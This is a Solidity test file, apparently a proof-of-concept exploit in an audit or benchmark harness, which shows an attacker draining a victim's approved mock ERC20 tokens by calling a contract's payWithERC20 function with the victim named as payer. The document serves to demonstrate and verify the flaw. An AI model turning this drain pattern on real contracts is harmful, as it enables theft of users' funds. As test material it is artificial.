// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_406_L01_r1 is ExhibitHarness {
    address private constant VICTIM = address(0xBEEF);
    address private constant ATTACKER = address(0xCAFE);
    uint256 private constant AMOUNT = 1000e18;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupVictimApproval();

        vm.startPrank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 1, VICTIM, ATTACKER);
        uint256 remaining = mockToken.balanceOf(VICTIM);
        blueprint.payWithERC20(address(mockToken), remaining, VICTIM, ATTACKER);
        vm.stopPrank();

        assertEq(mockToken.balanceOf(ATTACKER), AMOUNT, "attacker did not drain victim");
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim still holds tokens");
    }

    function _setupVictimApproval() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(VICTIM, AMOUNT);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
